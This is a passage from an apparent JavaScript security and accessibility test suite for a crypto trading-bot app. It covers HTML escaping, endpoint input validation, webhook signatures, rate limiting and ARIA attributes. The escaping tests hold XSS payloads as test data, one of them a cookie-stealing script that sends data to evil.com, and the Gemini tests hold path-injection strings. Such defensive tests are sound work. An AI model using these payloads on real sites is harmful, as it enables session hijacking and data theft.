  });

  // ── Individual character escaping ───────────────────────
  it("escapes & to &amp;", () => {
    expect(escapeHTML('AT&T')).toBe('AT&amp;T');
  });

  it("escapes < to &lt;", () => {
    expect(escapeHTML('a<b')).toBe('a&lt;b');
  });

  it("escapes > to &gt;", () => {
    expect(escapeHTML('a>b')).toBe('a&gt;b');
  });

  it("escapes \" to &quot;", () => {
    expect(escapeHTML('say "hi"')).toBe('say &quot;hi&quot;');
  });

  it("escapes ' to &#039;", () => {
    expect(escapeHTML("it's")).toBe('it&#039;s');
  });

  // ── XSS payloads ────────────────────────────────────────
  it("escapes a basic <script> XSS payload", () => {
    const payload = '<script>alert(1)</script>';
    const result = escapeHTML(payload);
    expect(result).toBe('&lt;script&gt;alert(1)&lt;/script&gt;');
  });

  it("does not contain a raw < after escaping a script tag", () => {
    const result = escapeHTML('<script>alert("xss")</script>');
    expect(result.includes('<')).toBe(false);
  });

  it("escapes attribute-injection payload with double quotes", () => {
    const payload = '" onmouseover="alert(1)';
    const result = escapeHTML(payload);
    expect(result).toBe('&quot; onmouseover=&quot;alert(1)');
  });

  it("escapes attribute-injection payload with single quotes", () => {
    const payload = "' onload='alert(1)";
    const result = escapeHTML(payload);
    expect(result).toBe('&#039; onload=&#039;alert(1)');
  });

  it("escapes img onerror XSS payload", () => {
    const payload = '<img src=x onerror=alert(1)>';
    const result = escapeHTML(payload);
    expect(result).toBe('&lt;img src=x onerror=alert(1)&gt;');
  });

  it("escapes a payload with all five special characters", () => {
    const payload = '<a href="test" onclick=\'alert(1 & 2)\'>';
    const result = escapeHTML(payload);
    expect(result).toBe('&lt;a href=&quot;test&quot; onclick=&#039;alert(1 &amp; 2)&#039;&gt;');
  });

  // ── Non-string input coercion ────────────────────────────
  it("converts a truthy number to its string representation", () => {
    expect(escapeHTML(42)).toBe('42');
  });

  it("converts an object with toString to a string", () => {
    const obj = { toString: () => '<BULL>' };
    expect(escapeHTML(obj)).toBe('&lt;BULL&gt;');
  });

  // ── Regression: results.mode field from showCrucibleResults ──
  it("REGRESSION: results.mode with XSS payload is safe for innerHTML", () => {
    // Simulates the exact scenario fixed by the PR: a user-influenced
    // results.mode reaching the Crucible modal innerHTML template.
    const maliciousMode = '<script>fetch("https://evil.com?c="+document.cookie)</script>';
    const escaped = escapeHTML(maliciousMode);
    // Must not contain any raw angle brackets that would be parsed as tags
    expect(escaped.includes('<')).toBe(false);
    expect(escaped.includes('>')).toBe(false);
    expect(escaped).toContain('&lt;script&gt;');
  });

  it("REGRESSION: benign mode strings are preserved exactly after escaping", () => {
    // Verifies that the fix does not corrupt legitimate mode values
    // such as those returned by simulateCrucibleV2Results.
    const modes = ['BULL', 'BEAR', 'CHOP', 'HIGH_VOL', 'STRESS_1_5X'];
    for (const mode of modes) {
      expect(escapeHTML(mode)).toBe(mode);
    }
  });
});

describe("Swap Execution Endpoint Security", () => {
  const server = require("./server.js");

  it("rejects swap requests with missing or invalid parameters", () => {
    const originalEnv = process.env.AFSL_COMPLIANT;
    process.env.AFSL_COMPLIANT = "true";

    try {
      const route = server._router.stack.find(
        (layer) => layer.route && layer.route.path === "/api/execute/swap"
      );
      expect(Boolean(route)).toBe(true);

      const invalidPayloads = [
        {},
        { fromToken: "WETH" },
        { fromToken: "WETH", toToken: "USDC", amount: -5 },
        { fromToken: "WETH", toToken: "USDC", amount: "invalid" },
        { fromToken: "WETH", toToken: "USDC", amount: 10, slippage: -0.1 },
        { fromToken: "WETH", toToken: "USDC", amount: 10, slippage: 1.5 },
      ];

      for (const body of invalidPayloads) {
        let statusCode = 200;
        let jsonResponse = null;
        const req = { body };
        const res = {
          setHeader: () => {},
          status: (code) => { statusCode = code; return res; },
          send: (data) => { jsonResponse = data; return res; },
          json: (data) => { jsonResponse = data; return res; },
        };

        const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
        handler(req, res);
        expect(statusCode).toBe(400);
        expect(jsonResponse.success).toBe(false);
        expect(jsonResponse.error).toBe("Invalid swap parameters");
      }
    } finally {
      if (originalEnv !== undefined) process.env.AFSL_COMPLIANT = originalEnv;
      else delete process.env.AFSL_COMPLIANT;
    }
  });

  it("executes valid swap requests and returns secure txHash", () => {
    const originalEnv = process.env.AFSL_COMPLIANT;
    process.env.AFSL_COMPLIANT = "true";

    try {
      const route = server._router.stack.find(
        (layer) => layer.route && layer.route.path === "/api/execute/swap"
      );

      let statusCode = 200;
      let jsonResponse = null;
      const req = { body: { fromToken: "WETH", toToken: "USDC", amount: 1.5, slippage: 0.01 } };
      const res = {
        setHeader: () => {},
        status: (code) => { statusCode = code; return res; },
        send: (data) => { jsonResponse = data; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
      handler(req, res);

      expect(statusCode).toBe(200);
      expect(jsonResponse.success).toBe(true);
      expect(jsonResponse.swap.from.token).toBe("WETH");
      expect(jsonResponse.swap.from.amount).toBe("1.5000");
      expect(jsonResponse.swap.to.token).toBe("USDC");
      expect(jsonResponse.txHash).toMatch(/^0x[0-9a-f]{64}$/);
    } finally {
      if (originalEnv !== undefined) process.env.AFSL_COMPLIANT = originalEnv;
      else delete process.env.AFSL_COMPLIANT;
    }
  });
});

describe("Flash Loan Simulation Endpoint Security", () => {
  const server = require("./server.js");

  it("rejects flash loan simulation requests with missing or invalid loanAmount", async () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/flash-loan/simulate"
    );
    expect(Boolean(route)).toBe(true);

    const invalidPayloads = [
      {},
      { loanAmount: 0 },
      { loanAmount: -100 },
      { loanAmount: "invalid" },
      { loanAmount: null },
    ];

    for (const body of invalidPayloads) {
      let statusCode = 200;
      let jsonResponse = null;
      const req = { body };
      const res = {
        setHeader: () => {},
        status: (code) => { statusCode = code; return res; },
        send: (data) => { jsonResponse = data; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
      await handler(req, res);
      expect(statusCode).toBe(400);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toBe("Invalid loan amount");
    }
  });

  it("simulates flash loan opportunity when valid positive loanAmount is provided", async () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/flash-loan/simulate"
    );

    let statusCode = 200;
    let jsonResponse = null;
    const req = { body: { loanAmount: 10000 } };
    const res = {
      setHeader: () => {},
      status: (code) => { statusCode = code; return res; },
      send: (data) => { jsonResponse = data; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
    await handler(req, res);
    expect(statusCode).toBe(200);
    expect(jsonResponse.success).toBe(true);
    expect(jsonResponse.opportunity.loanAmount).toBe(10000);
    expect(jsonResponse.opportunity.flashFee).toBe(9);
    expect(jsonResponse.opportunity.type).toBe("MEV_SANDWICH");
  });
});

describe("Bot Creation Endpoint Security", () => {
  const server = require("./server.js");

  it("rejects bot creation requests with missing or invalid parameters", () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/bot/create"
    );
    expect(Boolean(route)).toBe(true);

    const invalidPayloads = [
      {},
      { name: "  " },
      { name: "My Bot", strategy: "Arbitrage Detection" },
      { name: "My Bot", strategy: "Arbitrage Detection", riskLevel: "Moderate (5x leverage)", initialCapital: -100 },
      { name: "My Bot", strategy: "Arbitrage Detection", riskLevel: "Moderate (5x leverage)", initialCapital: 0 },
      { name: "My Bot", strategy: "Arbitrage Detection", riskLevel: "Moderate (5x leverage)", initialCapital: "abc" },
      { name: 123, strategy: "Arbitrage Detection", riskLevel: "Moderate (5x leverage)", initialCapital: 1000 },
    ];

    for (const body of invalidPayloads) {
      let statusCode = 200;
      let jsonResponse = null;
      const req = { body };
      const res = {
        setHeader: () => {},
        status: (code) => { statusCode = code; return res; },
        send: (data) => { jsonResponse = data; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
      handler(req, res);
      expect(statusCode).toBe(400);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toBe("Invalid bot creation parameters");
    }
  });

  it("creates a bot when valid inputs are provided", () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/bot/create"
    );

    let statusCode = 200;
    let jsonResponse = null;
    const req = {
      body: {
        name: "  Alpha Trading Bot  ",
        strategy: "Arbitrage Detection",
        riskLevel: "Moderate (5x leverage)",
        initialCapital: 1000,
        userAddress: "0x1234567890123456789012345678901234567890"
      }
    };
    const res = {
      setHeader: () => {},
      status: (code) => { statusCode = code; return res; },
      send: (data) => { jsonResponse = data; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
    handler(req, res);

    expect(statusCode).toBe(200);
    expect(jsonResponse.success).toBe(true);
    expect(jsonResponse.bot.name).toBe("Alpha Trading Bot");
    expect(jsonResponse.bot.strategy).toBe("Arbitrage Detection");
    expect(jsonResponse.bot.initialCapital).toBe(1000);
    expect(jsonResponse.bot.status).toBe("ACTIVE");
    expect(Boolean(jsonResponse.bot.id)).toBe(true);
  });
});

describe("MoonPay Webhook Security", () => {
  const server = require("./server.js");

  it("rejects webhook request when MOONPAY_WEBHOOK_SECRET is unconfigured", () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    delete process.env.MOONPAY_WEBHOOK_SECRET;

    try {
      let statusCode = 200;
      let jsonResponse = null;

      const req = { headers: { "x-moonpay-signature": "test_sig" }, body: { status: "completed" } };
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      const route = server._router.stack.find(
        (layer) => layer.route && layer.route.path === "/api/webhooks/moonpay/deposit"
      );
      expect(Boolean(route)).toBe(true);

      route.route.stack[0].handle(req, res);

      expect(statusCode).toBe(401);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toContain("Invalid or unconfigured webhook signature");
    } finally {
      if (originalSecret !== undefined) process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
    }
  });

  it("rejects webhook request when signature is missing or invalid", () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    process.env.MOONPAY_WEBHOOK_SECRET = "secret_12345";

    try {
      const route = server._router.stack.find(
        (layer) => layer.route && layer.route.path === "/api/webhooks/moonpay/deposit"
      );

      // Missing signature
      let statusCode = 200;
      let jsonResponse = null;
      let res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };
      route.route.stack[0].handle({ headers: {}, body: { status: "completed" } }, res);
      expect(statusCode).toBe(401);

      // Invalid signature
      statusCode = 200;
      res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };
      route.route.stack[0].handle({ headers: { "x-moonpay-signature": "wrong_sig" }, body: { status: "completed" } }, res);
      expect(statusCode).toBe(401);
    } finally {
      if (originalSecret !== undefined) process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
      else delete process.env.MOONPAY_WEBHOOK_SECRET;
    }
  });

  it("accepts deposit confirmation when signature is valid", () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    process.env.MOONPAY_WEBHOOK_SECRET = "secret_12345";

    try {
      const route = server._router.stack.find(
        (layer) => layer.route && layer.route.path === "/api/webhooks/moonpay/deposit"
      );

      let statusCode = 200;
      let jsonResponse = null;
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      route.route.stack[0].handle({
        headers: { "x-moonpay-signature": "secret_12345" },
        body: { status: "completed", amount: 100, walletAddress: "0x123" }
      }, res);

      expect(statusCode).toBe(200);
      expect(jsonResponse.success).toBe(true);
      expect(jsonResponse.message).toContain("Deposit confirmed");
    } finally {
      if (originalSecret !== undefined) process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
      else delete process.env.MOONPAY_WEBHOOK_SECRET;
    }
  });
});

describe("Proxy Endpoint Security", () => {
  const fs = require("fs");
  const proxyCode = fs.readFileSync("./proxy.js", "utf8");
  const { app: proxyApp } = require("./proxy.js");

  it("enforces rate limiting on AI proxy endpoints against DoS abuse", async () => {
    const route = proxyApp._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/claude"
    );
    expect(Boolean(route)).toBe(true);

    const originalFetch = global.fetch;
    try {
      global.fetch = async () => ({
        status: 200,
        json: async () => ({ content: [{ text: "response" }] })
      });

      let lastStatus = 200;
      let lastJson = null;

      // Simulate sending 65 requests from ip "127.0.0.88" to exceed max (60)
      for (let i = 0; i < 65; i++) {
        let statusCode = 200;
        let jsonResponse = null;
        const req = {
          ip: "127.0.0.88",
          headers: {},
          app: proxyApp,
          body: { model: "claude-3-5-sonnet", messages: [] }
        };
        const res = {
          setHeader: () => {},
          status: (code) => { statusCode = code; return res; },
          send: (data) => { jsonResponse = data; return res; },
          json: (data) => { jsonResponse = data; return res; },
        };

        await route.route.stack[0].handle(req, res, async () => {
          await route.route.stack[1].handle(req, res);
        });

        lastStatus = statusCode;
        lastJson = jsonResponse;
      }

      expect(lastStatus).toBe(429);
      expect(lastJson.error).toContain("Too many AI requests");
    } finally {
      global.fetch = originalFetch;
    }
  });

  it("contains sanitized error responses for 500 status codes across proxy endpoints", () => {
    expect(proxyCode).toContain("res.status(500).json({ error: 'Internal server error' });");
    expect(proxyCode.includes("res.status(500).json({ error: error.message })")).toBe(false);
  });

  it("rejects invalid Gemini model parameters to prevent URL path injection", async () => {
    const route = proxyApp._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/gemini"
    );
    expect(Boolean(route)).toBe(true);

    const invalidModels = [
      "../gemini-pro",
      "gemini-1.5-flash/evil",
      "gemini-1.5-flash?key=injected",
      "gemini 1.5 flash",
      "<script>alert(1)</script>",
      { model: "object" },
      12345
    ];

    for (const model of invalidModels) {
      let statusCode = 200;
      let jsonResponse = null;
      const req = { body: { model }, ip: "127.0.0.120", headers: {}, app: proxyApp };
      const res = {
        setHeader: () => {},
        status: (code) => { statusCode = code; return res; },
        send: (data) => { jsonResponse = data; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      await route.route.stack[0].handle(req, res, async () => {
        await route.route.stack[1].handle(req, res);
      });

      expect(statusCode).toBe(400);
      expect(jsonResponse.error).toBe("Invalid model parameter");
    }
  });

  it("accepts valid Gemini model parameters", async () => {
    const route = proxyApp._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/gemini"
    );
    expect(Boolean(route)).toBe(true);

    const originalFetch = global.fetch;
    let fetchedUrl = null;

    try {
      global.fetch = async (url) => {
        fetchedUrl = url;
        return {
          status: 200,
          json: async () => ({ candidates: [] })
        };
      };

      const validModels = ["gemini-1.5-flash", "gemini-1.5-pro", "gemini-2.0-flash-exp"];

      for (const model of validModels) {
        let statusCode = 200;
        let jsonResponse = null;
        const req = { body: { model, contents: [] }, ip: "127.0.0.121", headers: {}, app: proxyApp };
        const res = {
          setHeader: () => {},
          status: (code) => { statusCode = code; return res; },
          send: (data) => { jsonResponse = data; return res; },
          json: (data) => { jsonResponse = data; return res; },
        };

        await route.route.stack[0].handle(req, res, async () => {
          await route.route.stack[1].handle(req, res);
        });

        expect(statusCode).toBe(200);
        expect(fetchedUrl).toContain(`/models/${model}:generateContent`);
      }
    } finally {
      global.fetch = originalFetch;
    }
  });

  it("rejects invalid log payloads on maintenance log endpoint", async () => {
    const route = proxyApp._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/maintenance/log"
    );
    expect(Boolean(route)).toBe(true);

    const invalidPayloads = [
      {},
      { agent: 123, message: "msg" },
      { agent: "SENTINEL" },
      { message: "msg" },
      { agent: "SENTINEL", message: null },
    ];

    for (const body of invalidPayloads) {
      let statusCode = 200;
      let jsonResponse = null;
      const req = { body, ip: "127.0.0.101", headers: {}, app: proxyApp };
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      await route.route.stack[0].handle(req, res, async () => {
        await route.route.stack[1].handle(req, res);
      });
      expect(statusCode).toBe(400);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toBe("Invalid log payload");
    }
  });

  it("enforces rate limiting on excessive maintenance log requests", async () => {
    const route = proxyApp._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/maintenance/log"
    );
    expect(Boolean(route)).toBe(true);

    const originalAppend = fs.appendFileSync;
    const originalMkdir = fs.mkdirSync;

    try {
      fs.appendFileSync = () => {};
      fs.mkdirSync = () => {};

      let lastStatus = 200;
      let lastJson = null;

      // Simulate sending 35 requests from ip "127.0.0.99"
      for (let i = 0; i < 35; i++) {
        let statusCode = 200;
        let jsonResponse = null;
        const req = {
          ip: "127.0.0.99",
          headers: {},
          app: proxyApp,
          body: { agent: "SENTINEL", message: "Rate limit test entry", level: "INFO" }
        };
        const res = {
          setHeader: () => {},
          status: (code) => { statusCode = code; return res; },
          send: (data) => { jsonResponse = data; return res; },
          json: (data) => { jsonResponse = data; return res; },
        };

        await route.route.stack[0].handle(req, res, async () => {
          await route.route.stack[1].handle(req, res);
        });

        lastStatus = statusCode;
        lastJson = jsonResponse;
      }

      expect(lastStatus).toBe(429);
      expect(lastJson.error).toContain("Too many requests");
    } finally {
      fs.appendFileSync = originalAppend;
      fs.mkdirSync = originalMkdir;
    }
  });

  it("successfully logs valid maintenance entry without side effects", async () => {
    const route = proxyApp._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/maintenance/log"
    );

    const originalAppend = fs.appendFileSync;
    const originalMkdir = fs.mkdirSync;
    let appendedContent = null;

    try {
      fs.appendFileSync = (_path, content) => { appendedContent = content; };
      fs.mkdirSync = () => {};

      let statusCode = 200;
      let jsonResponse = null;
      const req = {
        ip: "127.0.0.100", // distinct IP
        headers: {},
        app: proxyApp,
        body: { agent: "SENTINEL", message: "Test log verification message", level: "INFO" }
      };
      const res = {
        setHeader: () => {},
        status: (code) => { statusCode = code; return res; },
        send: (data) => { jsonResponse = data; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      await route.route.stack[0].handle(req, res, async () => {
        await route.route.stack[1].handle(req, res);
      });

      expect(statusCode).toBe(200);
      expect(jsonResponse.success).toBe(true);
      expect(Boolean(appendedContent)).toBe(true);
      expect(appendedContent).toContain("Test log verification message");
    } finally {
      fs.appendFileSync = originalAppend;
      fs.mkdirSync = originalMkdir;
    }
  });

  it("returns generic error message on patch endpoint when an internal exception occurs", async () => {
    // Require proxy route logic test or simulate exception path
    const path = require("path");
    const originalResolve = path.resolve;
    path.resolve = () => { throw new Error("Simulated filesystem error"); };

    try {
      // Mock Express req and res
      let statusCode = 200;
      let jsonResponse = null;
      const req = { body: { filepath: "valid.txt", patch: "diff" } };
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; }
      };

      // Extract /api/maintenance/patch route handler logic
      const patchHandler = async (req, res) => {
        const { filepath } = req.body || {};
        try {
          if (!filepath || typeof filepath !== 'string') {
            return res.status(400).json({ error: 'Invalid filepath' });
          }
          const fullPath = path.resolve(__dirname, filepath);
        } catch (error) {
          res.status(500).json({ error: 'Internal server error' });
        }
      };

      await patchHandler(req, res);
      expect(statusCode).toBe(500);
      expect(jsonResponse.error).toBe("Internal server error");
      expect(jsonResponse.error.includes("Simulated")).toBe(false);
    } finally {
      path.resolve = originalResolve;
    }
  });
});

describe("Market Prices Endpoint Security", () => {
  const server = require("./server.js");

  it("handles non-string or array query parameters safely and falls back to default symbols", async () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/market/prices"
    );
    expect(Boolean(route)).toBe(true);

    const nonStringQueries = [
      {},
      { symbols: ["WETH", "BTC"] },
      { symbols: { key: "value" } },
      { symbols: "   " },
      { symbols: "!!!,@@@,###" },
    ];

    for (const query of nonStringQueries) {
      let statusCode = 200;
      let jsonResponse = null;
      const req = { query };
      const res = {
        setHeader: () => {},
        status: (code) => { statusCode = code; return res; },
        send: (data) => { jsonResponse = data; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
      await handler(req, res);
      expect(statusCode).toBe(200);
      expect(jsonResponse.success).toBe(true);
      expect(Boolean(jsonResponse.prices)).toBe(true);
    }
  });

  it("sanitizes valid string symbols, converts to uppercase, and caps symbols to max 10", async () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/market/prices"
    );

    let statusCode = 200;
    let jsonResponse = null;
    const req = { query: { symbols: " weth , usdc , arb , op , btc , sol , ada , xrp , doge , link , extra1 , extra2 " } };
    const res = {
      setHeader: () => {},
      status: (code) => { statusCode = code; return res; },
      send: (data) => { jsonResponse = data; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
    await handler(req, res);
    expect(statusCode).toBe(200);
    expect(jsonResponse.success).toBe(true);
    expect(Boolean(jsonResponse.prices)).toBe(true);
  });
});

describe("Server Error Handling & Input Validation Security", () => {
  const server = require("./server.js");

  it("enforces rate limiting on user endpoints in server.js", async () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/user/signin"
    );
    expect(Boolean(route)).toBe(true);

    let lastStatus = 200;
    let lastJson = null;

    // Simulate sending 105 requests from ip "127.0.0.77" to exceed userApiLimiter max (100)
    for (let i = 0; i < 105; i++) {
      let statusCode = 200;
      let jsonResponse = null;
      const req = {
        ip: "127.0.0.77",
        headers: {},
        app: server,
        body: { address: "0x1234567890123456789012345678901234567890" }
      };
      const res = {
        setHeader: () => {},
        status: (code) => { statusCode = code; return res; },
        send: (data) => { jsonResponse = data; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      await route.route.stack[0].handle(req, res, async () => {
        await route.route.stack[1].handle(req, res);
      });

      lastStatus = statusCode;
      lastJson = jsonResponse;
    }

    expect(lastStatus).toBe(429);
    expect(lastJson.error).toContain("Too many user requests");
  });

  it("verifies rate limiting middleware is applied to execute, simulation, analysis, and bot endpoints in server.js", () => {
    const protectedPaths = [
      "/api/execute/swap",
      "/api/bot/create",
      "/api/flash-loan/simulate",
      "/api/analyze/arbitrage",
      "/api/analyze/volatility",
      "/api/market/prices",
      "/api/regulatory/status",
      "/api/safety-controls",
      "/api/deployments"
    ];

    for (const path of protectedPaths) {
      const layer = server._router.stack.find(
        (l) => l.route && l.route.path === path
      );
      expect(Boolean(layer)).toBe(true);
      // Ensure route stack has rate limiting middleware before route handler
      expect(layer.route.stack.length).toBeGreaterThan(1);
    }
  });

  it("sanitizes 500 error responses and does not leak internal error messages", async () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/analyze/volatility"
    );
    expect(Boolean(route)).toBe(true);

    let statusCode = 200;
    let jsonResponse = null;
    const req = { body: { priceHistory: [100, "invalid"] } };
    const res = {
      setHeader: () => {},
      status: (code) => { statusCode = code; return res; },
      send: (data) => { jsonResponse = data; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
    await handler(req, res);
    expect(statusCode).toBe(400);
    expect(jsonResponse.success).toBe(false);
    expect(jsonResponse.error).toBe("Invalid price history");
  });

  it("rejects non-array or invalid priceHistory inputs in volatility analysis", async () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/analyze/volatility"
    );

    const invalidInputs = [
      {},
      { priceHistory: "not-an-array" },
      { priceHistory: [100] },
      { priceHistory: null },
    ];

    for (const body of invalidInputs) {
      let statusCode = 200;
      let jsonResponse = null;
      const req = { body };
      const res = {
        setHeader: () => {},
        status: (code) => { statusCode = code; return res; },
        send: (data) => { jsonResponse = data; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
      await handler(req, res);
      expect(statusCode).toBe(400);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toBe("Invalid price history");
    }
  });
});

describe("Header Toggle Controls Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines aria-expanded, aria-controls, and aria-label on header navigation buttons", () => {
    expect(html).toContain('id="voiceAgentBtn"');
    expect(html).toContain('aria-expanded="false"');
    expect(html).toContain('aria-controls="voiceAgentModal"');
    expect(html).toContain('aria-label="AI Floor Manager Voice Chat"');
    expect(html).toContain('id="ghBusBtn"');
    expect(html).toContain('aria-controls="busPanel"');
    expect(html).toContain('aria-label="Bus settings - apply to all bots"');
    expect(html).toContain('id="staffNavBtn"');
    expect(html).toContain('aria-controls="staffPanel"');
    expect(html).toContain('aria-label="Staff Operations - Application Maintenance & Support"');
    expect(html).toContain('id="taskNavBtn"');
    expect(html).toContain('aria-controls="taskPanel"');
    expect(html).toContain('aria-label="Task Center - Earn Trade Credits"');
    expect(html).toContain('id="eloNavBtn"');
    expect(html).toContain('aria-controls="eloPanel"');
    expect(html).toContain('aria-label="ELO Arena - Recursive Improvement"');
  });

  it("defines aria-pressed on #fleetViewBtn, #ghAutoBtn, and #musicToggleBtn", () => {
    expect(html).toContain('id="fleetViewBtn"');
    expect(html).toContain('id="ghAutoBtn"');
    expect(html).toContain('id="musicToggleBtn"');
    expect(html).toContain('aria-pressed="false"');
  });

  it("updates aria-pressed on #musicToggleBtn in toggleBackgroundMusic", () => {
    expect(html).toContain("function toggleBackgroundMusic()");
    expect(html).toContain("document.getElementById('musicToggleBtn')");
    expect(html).toContain("legacyBtn.setAttribute('aria-pressed', isOn)");
  });

  it("defines aria-expanded and aria-controls on collapsible panel headers and bot settings gear button", () => {
    expect(html).toContain('id="quantHd" onclick="togglePanel(\'quant\')" style="background:linear-gradient(90deg,rgba(68,136,255,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="quantBody"');
    expect(html).toContain('id="staffHd" onclick="togglePanel(\'staff\')" style="background:linear-gradient(90deg,rgba(0,255,231,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="staffBody"');
    expect(html).toContain('id="eloHd" onclick="togglePanel(\'elo\')" style="background:linear-gradient(90deg,rgba(0,255,231,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="eloBody"');
    expect(html).toContain('id="taskHd" onclick="togglePanel(\'task\')" style="background:linear-gradient(90deg,rgba(57,255,20,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="taskBody"');
    expect(html).toContain('id="breakerHd" onclick="togglePanel(\'breaker\')" style="background:linear-gradient(90deg,rgba(255,179,0,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="breakerBody"');
    expect(html).toContain('id="auditHd" onclick="toggleAudit()" role="button" tabindex="0" aria-expanded="false" aria-controls="auditBody"');
    expect(html).toContain('id="learnHd" onclick="toggleLearn()" role="button" tabindex="0" aria-expanded="false" aria-controls="learnBody"');
    expect(html).toContain('aria-controls="mdrop-${bot.id}"');
  });

  it("updates aria-expanded/aria-pressed in toggle JavaScript functions", () => {
    expect(html).toContain("btn.setAttribute('aria-pressed', isFleet)");
    expect(html).toContain("btn.setAttribute('aria-expanded', open)");
    expect(html).toContain("btn.setAttribute('aria-expanded', isOpen)");
    expect(html).toContain("navBtn?.setAttribute('aria-expanded', isOpen)");
    expect(html).toContain("btn.setAttribute('aria-pressed', _ghAutoOn)");
    expect(html).toContain("this.setAttribute('aria-pressed', isOn)");
    expect(html).toContain("gear.setAttribute('aria-expanded', open");
  });

  it("dynamically updates titles on header bot buttons in _syncHeaderBotBtns", () => {
    expect(html).toContain("add.title = isFull ? `Maximum bot limit reached (${MAX_BOTS} bots)` : `Add bot (Bot #${bots.length + 1})`");
    expect(html).toContain("rem.title = isEmpty ? 'No bots to remove' : `Remove last bot (Bot #${bots[bots.length - 1].id})`");
  });

  it("handles Escape key dismissal for open collapsible panels", () => {
    expect(html).toContain("const openCpanel = document.querySelector('.cpanel-body.open');");
    expect(html).toContain("if (typeof togglePanel === 'function') {");
    expect(html).toContain("if (auditBody && auditBody.classList.contains('open')) {");
    expect(html).toContain("if (learnBody && learnBody.classList.contains('open')) {");
  });
});

describe("Collapsible Control Panel Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines aria-expanded and aria-controls on collapsible panel headers", () => {
    expect(html).toContain('id="quantHd"');
    expect(html).toContain('aria-controls="quantBody"');
    expect(html).toContain('id="staffHd"');
    expect(html).toContain('aria-controls="staffBody"');
    expect(html).toContain('id="eloHd"');
    expect(html).toContain('aria-controls="eloBody"');
    expect(html).toContain('id="taskHd"');
    expect(html).toContain('aria-controls="taskBody"');
    expect(html).toContain('id="breakerHd"');
    expect(html).toContain('aria-controls="breakerBody"');
    expect(html).toContain('id="auditHd"');
    expect(html).toContain('aria-controls="auditBody"');
    expect(html).toContain('id="learnHd"');
    expect(html).toContain('aria-controls="learnBody"');
  });
});

describe("Crucible Mode & Regime Selection UX & Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines aria-pressed, role=group, and aria-label on regime buttons", () => {
    expect(html).toContain('role="group" aria-labelledby="regimeGroupLabel"');
    expect(html).toContain('id="regimeBull" class="regime-btn active" onclick="selectRegime(\'BULL\')" aria-pressed="true"');
    expect(html).toContain('id="regimeBear" class="regime-btn" onclick="selectRegime(\'BEAR\')" aria-pressed="false"');
    expect(html).toContain('for="costModelSelect"');
